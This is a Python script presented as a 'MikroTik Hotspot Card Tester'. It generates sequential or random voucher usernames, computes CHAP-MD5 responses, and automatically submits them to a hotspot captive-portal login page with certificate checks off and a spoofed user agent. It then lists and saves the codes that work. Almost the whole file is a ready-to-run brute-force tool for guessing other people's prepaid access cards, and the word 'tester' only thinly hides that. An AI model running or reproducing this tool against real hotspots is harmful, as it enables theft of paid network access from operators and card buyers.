#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
MikroTik Hotspot Card Tester
Developer: Omar Abubakar Al-Amoudi
Instagram: @om_.772
Version: 3.0 — Colorful Edition
"""

import os
import sys
import re
import time
import random
import hashlib
import urllib.parse
from typing import Tuple, Dict, List

try:
    import requests
    from bs4 import BeautifulSoup
except ImportError:
    print("[!] Run: pip install requests beautifulsoup4")
    sys.exit(1)

try:
    from rich.console import Console
    from rich.table import Table
    from rich.progress import Progress, SpinnerColumn, TextColumn, BarColumn
    from rich.panel import Panel
    from rich.text import Text
    from rich.columns import Columns
    from rich.layout import Layout
    from rich import box
    from rich.theme import Theme
    from rich.prompt import Prompt, IntPrompt, FloatPrompt
    RICH_AVAILABLE = True
except ImportError:
    RICH_AVAILABLE = False
    print("[!] For better visuals, run: pip install rich")

import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


# ================================================================
# Console Setup
# ================================================================

if RICH_AVAILABLE:
    custom_theme = Theme({
        "info": "bold cyan",
        "success": "bold green",
        "fail": "bold red",
        "warning": "bold yellow",
        "error": "bold red",
        "highlight": "bold magenta",
        "dim": "dim white",
        "title": "bold yellow",
        "developer": "bold cyan",
        "instagram": "bold magenta",
        "prompt": "bold green",
    })
    console = Console(theme=custom_theme)
else:
    console = None


def cprint(text, style="", end="\n"):
    """Print with color if rich available"""
    if console and style:
        console.print(text, style=style, end=end)
    else:
        print(text, end=end)


# ================================================================
# MikroTik Variable Extraction
# ================================================================

def extract_vars(html: str, base_url: str) -> Dict[str, str]:
    v = {}
    soup = BeautifulSoup(html, 'html.parser')
    for inp in soup.find_all('input'):
        name = inp.get('name', '')
        val = inp.get('value', '')
        if name:
            v[name] = val
    form = soup.find('form')
    if form and form.get('action'):
        action = form['action']
        if action.startswith('http'):
            v['action_url'] = action
        else:
            parsed = urllib.parse.urlparse(base_url)
            base = f"{parsed.scheme}://{parsed.netloc}"
            v['action_url'] = base + action if action.startswith('/') else base + '/' + action
    for tag in ['chap-id', 'chap-challenge', 'plain-passwd', 'link-login', 'link-login-only']:
        m = re.search(r'name=["\']' + tag + r'["\'][^>]*value=["\']([^"\']*)', html, re.I)
        if m:
            v[tag] = m.group(1)
    return v


def chap_md5(chap_id, password, challenge):
    try:
        cid = bytes.fromhex(chap_id)
    except:
        cid = chap_id.encode()
    try:
        chl = bytes.fromhex(challenge)
    except:
        chl = challenge.encode()
    return hashlib.md5(cid + password.encode() + chl).hexdigest()


def test_card(base_url, username, password="", delay=0.1, timeout=10):
    result = {'username': username, 'password': password, 'status': 'error', 'time': 0, 'msg': ''}
    s = requests.Session()
    s.verify = False
    s.headers['User-Agent'] = 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36'
    start = time.time()
    try:
        r = s.get(base_url, timeout=timeout)
        if r.status_code != 200:
            result['msg'] = f'HTTP {r.status_code}'
            return result
        html = r.text
        v = extract_vars(html, base_url)
        action = v.get('action_url', '') or v.get('link-login', '') or v.get('link-login-only', '')
        if not action:
            parsed = urllib.parse.urlparse(base_url)
            action = f"{parsed.scheme}://{parsed.netloc}/login"
        data = {k: val for k, val in v.items() if k != 'action_url'}
        data['username'] = username
        chap_id = v.get('chap-id', '')
        challenge = v.get('chap-challenge', '')
        if chap_id and challenge and password:
            data['chap-id'] = chap_id
            data['chap-challenge'] = challenge
            data['chap-response'] = chap_md5(chap_id, password, challenge).upper()
            data['password'] = ''
        else:
            data['password'] = password
        time.sleep(delay)
        r2 = s.post(action, data=data, timeout=timeout, allow_redirects=True)
        txt = r2.text.lower()
        result['time'] = round(time.time() - start, 3)
        success_words = ['welcome', 'success', 'logged', 'ok', 'thank you', 'already logged', 'access granted', 'connected']
        fail_words = ['failed', 'error', 'invalid', 'incorrect', 'wrong', 'denied', 'rejected', 'not found', 'challenge failed', 'authentication failed', 'access denied']
        success = any(w in txt for w in success_words)
        fail = any(w in txt for w in fail_words)
        final = r2.url.lower()
        login_in_final = 'login' in final
        if success and not fail:
            result['status'] = 'success'
        elif fail and not success:
            result['status'] = 'fail'
            result['msg'] = 'Rejected'
        elif not login_in_final and 'error' not in final:
            result['status'] = 'success'
        elif len(txt) < 300:
            result['status'] = 'success'
        else:
            result['status'] = 'fail'
            result['msg'] = 'Unexpected'
    except requests.exceptions.Timeout:
        result['msg'] = 'Timeout'
    except Exception as e:
        result['msg'] = str(e)[:60]
    s.close()
    return result


def generate_cards(prefix, start, count, digits, mode, pass_template=""):
    cards = []
    for i in range(start, start + count):
        uname = f"{prefix}{i:0{digits}d}"
        if mode == 'useronly':
            cards.append((uname, ''))
        elif mode == 'userpass':
            cards.append((uname, uname))
        elif mode == 'hiddenpass':
            pwd = pass_template.replace('{USER}', uname) if pass_template else ''
            cards.append((uname, pwd))
    return cards


def generate_random_cards(prefix, count, digits, mode, pass_template=""):
    cards = []
    seen = set()
    while len(cards) < count:
        rand_num = random.randint(10**(digits-1), 10**digits - 1)
        if rand_num in seen:
            continue
        seen.add(rand_num)
        uname = f"{prefix}{rand_num:0{digits}d}"
        if mode == 'useronly':
            cards.append((uname, ''))
        elif mode == 'userpass':
            cards.append((uname, uname))
        elif mode == 'hiddenpass':
            pwd = pass_template.replace('{USER}', uname) if pass_template else ''
            cards.append((uname, pwd))
    return cards


def clear():
    os.system('clear' if os.name == 'posix' else 'cls')


def banner():
    """Display colorful banner"""
    clear()
    
    if RICH_AVAILABLE:
        title_text = Text()
        title_text.append("███╗   ███╗██╗██╗  ██╗██████╗  ██████╗ ████████╗\n", style="bold cyan")
        title_text.append("████╗ ████║██║██║ ██╔╝██╔══██╗██╔═══██╗╚══██╔══╝\n", style="bold cyan")
        title_text.append("██╔████╔██║██║█████╔╝ ██████╔╝██║   ██║   ██║   \n", style="bold cyan")
        title_text.append("██║╚██╔╝██║██║██╔═██╗ ██╔══██╗██║   ██║   ██║   \n", style="bold cyan")
        title_text.append("██║ ╚═╝ ██║██║██║  ██╗██║  ██║╚██████╔╝   ██║   \n", style="bold cyan")
        title_text.append("╚═╝     ╚═╝╚═╝╚═╝  ╚═╝╚═╝  ╚═╝ ╚═════╝    ╚═╝   \n", style="bold cyan")
        
        subtitle = Text()
        subtitle.append("██████╗ █████╗ ██████╗ ██████╗ \n", style="bold yellow")
        subtitle.append("██╔════╝██╔══██╗██╔══██╗██╔══██╗\n", style="bold yellow")
        subtitle.append("██║     ███████║██████╔╝██████╔╝\n", style="bold yellow")
        subtitle.append("██║     ██╔══██║██╔══██╗██╔══██╗\n", style="bold yellow")
        subtitle.append("╚██████╗██║  ██║██║  ██║██████╔╝\n", style="bold yellow")
        subtitle.append(" ╚═════╝╚═╝  ╚═╝╚═╝  ╚═╝╚═════╝ \n", style="bold yellow")
        
        version_text = Text("             HOTSPOT CARD TESTER v3.0\n", style="bold white on blue")
        
        dev_panel = Panel(
            Text.assemble(
                ("Developer: ", "bold white"),
                ("Omar Abubakar Al-Amoudi", "bold cyan"),
                "\n",
                ("Instagram: ", "bold white"),
                ("@om_.772", "bold magenta"),
            ),
            box=box.ROUNDED,
            border_style="bright_yellow",
            padding=(1, 4),
        )
        
        main_panel = Panel(
            Text.assemble(title_text, subtitle, version_text),
            box=box.HEAVY,
            border_style="bright_cyan",
        )
        
        layout = Layout()
        layout.split_column(
            Layout(main_panel, size=16),
            Layout(dev_panel, size=5),
        )
        
        console.print(layout)
    else:
        print("""
╔══════════════════════════════════════════════════════════╗
║     MikroTik Hotspot Card Tester v3.0                   ║
║     Developer: Omar Abubakar Al-Amoudi                  ║
║     Instagram: @om_.772                                 ║
╚══════════════════════════════════════════════════════════╝
        """)


def print_step_header(step_num, title, color="bold cyan"):
    """Print a styled step header"""
    if RICH_AVAILABLE:
        console.print(f"\n{'─' * 55}", style="dim")
        console.print(f"  [{color}]◆[/{color}] Step {step_num}: {title}", style=color)
        console.print(f"{'─' * 55}", style="dim")
    else:
        print(f"\n--- Step {step_num}: {title} ---")


def print_option(num, text, color="white"):
    """Print a styled option"""
    if RICH_AVAILABLE:
        console.print(f"    [{color}]►[/{color}] {num}) {text}")
    else:
        print(f"    [{num}] {text}")


def get_colored_input(prompt_text, default=None, color="bold green", password=False):
    """Get input with colored prompt"""
    if RICH_AVAILABLE:
        if password:
            from rich.prompt import Prompt
            val = Prompt.ask(f"\n  [{color}]╰─►[/{color}] {prompt_text}", password=True)
        else:
            val = input(f"\n └─ {prompt_text}")
        if not val and default is not None:
            return str(default)
        return val
    else:
        prompt = f"\n  ╰─► {prompt_text}"
        if default is not None:
            prompt += f" [{default}]"
        if password:
            import getpass
            try:
                val = getpass.getpass(prompt + ": ")
            except:
                val = input(prompt + ": ")
        else:
            val = input(prompt + ": ")
        if not val and default is not None:
            return str(default)
        return val


def run():
    banner()
    
    # ================================================================
    # STEP 1: URL
    # ================================================================
    print_step_header(1, "Login URL")
    base_url = get_colored_input("Enter login page URL (e.g., http://192.168.88.1/login):").strip()
    
    if not base_url:
        cprint("\n  [!] URL is required!", style="bold red")
        return
    if not base_url.startswith('http'):
        base_url = 'http://' + base_url
        cprint(f"  [i] Added http:// → {base_url}", style="dim")

    # ================================================================
    # STEP 2: Card Mode
    # ================================================================
    print_step_header(2, "Card Authentication Mode")
    
    options_table = Table(box=box.ROUNDED, border_style="cyan")
    options_table.add_column("#", style="bold yellow")
    options_table.add_column("Mode", style="bold white")
    options_table.add_column("Description", style="dim")
    
    options_table.add_row("1", "Username Only", "No password required")
    options_table.add_row("2", "Username + Password", "Both = same value")
    options_table.add_row("3", "Hidden Password", "Custom password template")
    
    if RICH_AVAILABLE:
        console.print(options_table)
    
    mode_choice = get_colored_input("Choose (1-3):").strip()
    modes = {'1': 'useronly', '2': 'userpass', '3': 'hiddenpass'}
    mode = modes.get(mode_choice, 'userpass')
    
    cprint(f"  ✓ Selected: {mode}", style="bold green")

    # ================================================================
    # STEP 3: Card Settings
    # ================================================================
    print_step_header(3, "Card Generation Settings")
    
    gen_table = Table(box=box.ROUNDED, border_style="yellow")
    gen_table.add_column("#", style="bold yellow")
    gen_table.add_column("Method", style="bold white")
    gen_table.add_column("Use Case", style="dim")
    
    gen_table.add_row("1", "Sequential", "Cards like 1, 2, 3... Good for known ranges")
    gen_table.add_row("2", "Random", "Unique random numbers. Good for unknown ranges")
    
    if RICH_AVAILABLE:
        console.print(gen_table)
    
    gen_choice = get_colored_input("Choose generation method (1-2):").strip()

    prefix = get_colored_input("Prefix (e.g., 1w):").strip()
    
    try:
        digits = int(get_colored_input("Number of digits after prefix (e.g., 8):", default=8))
    except:
        digits = 8
    
    try:
        count = int(get_colored_input("Number of cards to test:", default=100))
    except:
        count = 100
    
    try:
        delay = float(get_colored_input("Guess speed in seconds (0 = max, 0.1 = safe):", default=0.1))
    except:
        delay = 0.1

    start = 1
    if gen_choice == '1':
        try:
            start = int(get_colored_input("Starting number (e.g., 1):", default=1))
        except:
            start = 1

    pass_template = ""
    if mode == 'hiddenpass':
        pass_template = get_colored_input("Password template (use {USER} for username):")

    # Generate cards
    if gen_choice == '2':
        cards = generate_random_cards(prefix, count, digits, mode, pass_template)
        gen_type = "Random"
    else:
        cards = generate_cards(prefix, start, count, digits, mode, pass_template)
        gen_type = f"Sequential (start: {start})"

    # ================================================================
    # STEP 4: Confirmation
    # ================================================================
    print_step_header(4, "Confirmation & Sample")
    
    # Sample cards
    sample_table = Table(title=f"Sample Cards (showing {min(5, count)} of {count})", 
                          box=box.SQUARE, border_style="cyan")
    sample_table.add_column("#", style="bold yellow")
    sample_table.add_column("Username", style="bold white")
    sample_table.add_column("Password", style="dim")
    
    for i, (u, p) in enumerate(cards[:5], 1):
        p_show = p if p else '(none)' if mode != 'useronly' else '(not needed)'
        sample_table.add_row(str(i), u, p_show)
    
    if RICH_AVAILABLE:
        console.print(sample_table)
    
    # Summary
    summary = Panel(
        Text.assemble(
            ("URL: ", "bold white"), (f"{base_url}\n", "cyan"),
            ("Mode: ", "bold white"), (f"{mode}\n", "green"),
            ("Generation: ", "bold white"), (f"{gen_type}\n", "yellow"),
            ("Cards: ", "bold white"), (f"{count}\n", "cyan"),
            ("Speed: ", "bold white"), (f"{delay}s per card\n", "yellow"),
            ("Prefix: ", "bold white"), (f"'{prefix}' + {digits} digits", "magenta"),
        ),
        title="[bold green]Test Configuration[/bold green]",
        border_style="green",
        box=box.ROUNDED,
    )
    
    if RICH_AVAILABLE:
        console.print(summary)
    
    input("\n    Press Enter to start testing...")
    
    # ================================================================
    # TESTING PHASE
    # ================================================================
    banner()
    
    status_panel = Panel(
        Text.assemble(
            ("  STARTING TEST...\n\n", "bold yellow"),
            ("  URL: ", "bold white"), (f"{base_url}\n", "cyan"),
            ("  Mode: ", "bold white"), (f"{mode}\n", "green"),
            ("  Cards: ", "bold white"), (f"{count}\n", "yellow"),
        ),
        border_style="bright_yellow",
        box=box.HEAVY,
    )
    
    if RICH_AVAILABLE:
        console.print(status_panel)
        console.print(f"\n{'━' * 55}", style="dim")
    else:
        print("\n=== STARTING TEST ===")
        print(f"URL: {base_url}")
        print(f"Mode: {mode}")
        print(f"Cards: {count}")
        print("━" * 55)

    success = []
    fail = []
    errors = []
    tested = 0
    total_start = time.time()

    # Progress display
    if RICH_AVAILABLE:
        with Progress(
            SpinnerColumn(),
            TextColumn("[progress.description]{task.description}"),
            BarColumn(),
            TextColumn("[progress.percentage]{task.percentage:>3.0f}%"),
            TextColumn("({task.completed}/{task.total})"),
            console=console,
        ) as progress:
            task = progress.add_task("[cyan]Testing cards...", total=count)
            
            try:
                for uname, pwd in cards:
                    res = test_card(base_url, uname, pwd, delay)
                    tested += 1
                    progress.update(task, advance=1)
                    
                    if res['status'] == 'success':
                        success.append(res)
                        pwd_show = pwd if pwd else '(none)'
                        progress.console.print(f"  ✅ [{tested}/{count}] {uname} | {pwd_show} ({res['time']}s)", style="bold green")
                    elif res['status'] == 'fail':
                        fail.append(res)
                    else:
                        errors.append(res)
                        
            except KeyboardInterrupt:
                progress.console.print("\n  [!] Stopped by user", style="bold yellow")
    else:
        try:
            for uname, pwd in cards:
                tested += 1
                print(f"\r  [{tested}/{count}] {uname}...", end="", flush=True)
                res = test_card(base_url, uname, pwd, delay)
                if res['status'] == 'success':
                    success.append(res)
                    pwd_show = pwd if pwd else '(none)'
                    print(f"\r  ✅ [{tested}/{count}] {uname} | {pwd_show} ({res['time']}s)")
                elif res['status'] == 'fail':
                    fail.append(res)
                else:
                    errors.append(res)
        except KeyboardInterrupt:
            print("\n  [!] Stopped by user")

    total = time.time() - total_start

    # ================================================================
    # FINAL RESULTS
    # ================================================================
    banner()
    
    avg_time = total / max(tested, 1)
    
    # Stats
    stats_table = Table(title="📊 Statistics", box=box.DOUBLE_EDGE, border_style="cyan")
    stats_table.add_column("Metric", style="bold white")
    stats_table.add_column("Value", style="bold yellow")
    
    stats_table.add_row("Cards Tested", str(tested))
    stats_table.add_row("Total Time", f"{total:.2f}s")
    stats_table.add_row("Avg Per Card", f"{avg_time:.3f}s")
    stats_table.add_row("Working", f"[bold green]{len(success)}[/bold green]")
    stats_table.add_row("Failed", f"[bold red]{len(fail)}[/bold red]")
    stats_table.add_row("Errors", f"[bold yellow]{len(errors)}[/bold yellow]")
    
    if RICH_AVAILABLE:
        console.print(stats_table)
    else:
        print(f"\nTested: {tested}")
        print(f"Time: {total:.2f}s")
        print(f"Average: {avg_time:.3f}s")
        print(f"Working: {len(success)}")
        print(f"Failed: {len(fail)}")
        print(f"Errors: {len(errors)}")

    # Working cards
    if success:
        if RICH_AVAILABLE:
            working_table = Table(title=f"✅ Working Cards ({len(success)})", 
                                  box=box.ROUNDED, border_style="green")
            working_table.add_column("#", style="bold yellow")
            working_table.add_column("Username", style="bold green")
            working_table.add_column("Password", style="dim")
            working_table.add_column("Time", style="cyan")
            
            for i, s in enumerate(success, 1):
                p = s['password'] if s['password'] else '(none)'
                working_table.add_row(str(i), s['username'], p, f"{s['time']}s")
            
            console.print(working_table)
        else:
            print(f"\n✅ Working Cards ({len(success)}):")
            print("-" * 40)
            for s in success:
                p = s['password'] if s['password'] else '(none)'
                print(f"  {s['username']} | {p} | {s['time']}s")
    
    if fail:
        cprint(f"\n  ❌ Failed: {len(fail)}", style="bold red")
    if errors:
        cprint(f"  ⚠ Errors: {len(errors)}", style="bold yellow")

    # Save results
    if success:
        fname = f"results_{int(time.time())}.txt"
        try:
            with open(fname, 'w', encoding='utf-8') as f:
                f.write("=" * 60 + "\n")
                f.write("MIKROTIK HOTSPOT CARD TEST RESULTS\n")
                f.write("=" * 60 + "\n")
                f.write(f"Developer: Omar Abubakar Al-Amoudi\n")
                f.write(f"Instagram: @om_.772\n")
                f.write(f"Date: {time.strftime('%Y-%m-%d %H:%M:%S')}\n")
                f.write(f"URL: {base_url}\n")
                f.write(f"Mode: {mode}\n")
                f.write(f"Cards Tested: {tested}\n")
                f.write(f"Time: {total:.2f}s\n")
                f.write("=" * 60 + "\n\n")
                f.write(f"✅ WORKING CARDS ({len(success)}):\n")
                f.write("-" * 40 + "\n")
                for s in success:
                    p = s['password'] if s['password'] else '(none)'
                    f.write(f"  {s['username']}:{p}\n")
            cprint(f"\n  💾 Results saved to: {fname}", style="bold green")
        except Exception as e:
            cprint(f"\n  [!] Could not save results: {e}", style="bold red")

    # Footer
    if RICH_AVAILABLE:
        footer = Panel(
            Text.assemble(
                ("Developer: ", "bold white"),
                ("Omar Abubakar Al-Amoudi", "bold cyan"),
                ("  |  Instagram: ", "bold white"),
                ("@om_.772", "bold magenta"),
            ),
            border_style="bright_yellow",
            box=box.ROUNDED,
        )
        console.print(footer)
    
    input("\n    Press Enter to exit...")


if __name__ == "__main__":
    try:
        run()
    except KeyboardInterrupt:
        cprint("\n\n  [!] Exiting...", style="bold yellow")
    except Exception as e:
        cprint(f"\n  [!] Unexpected error: {e}", style="bold red")
        import traceback
        traceback.print_exc()
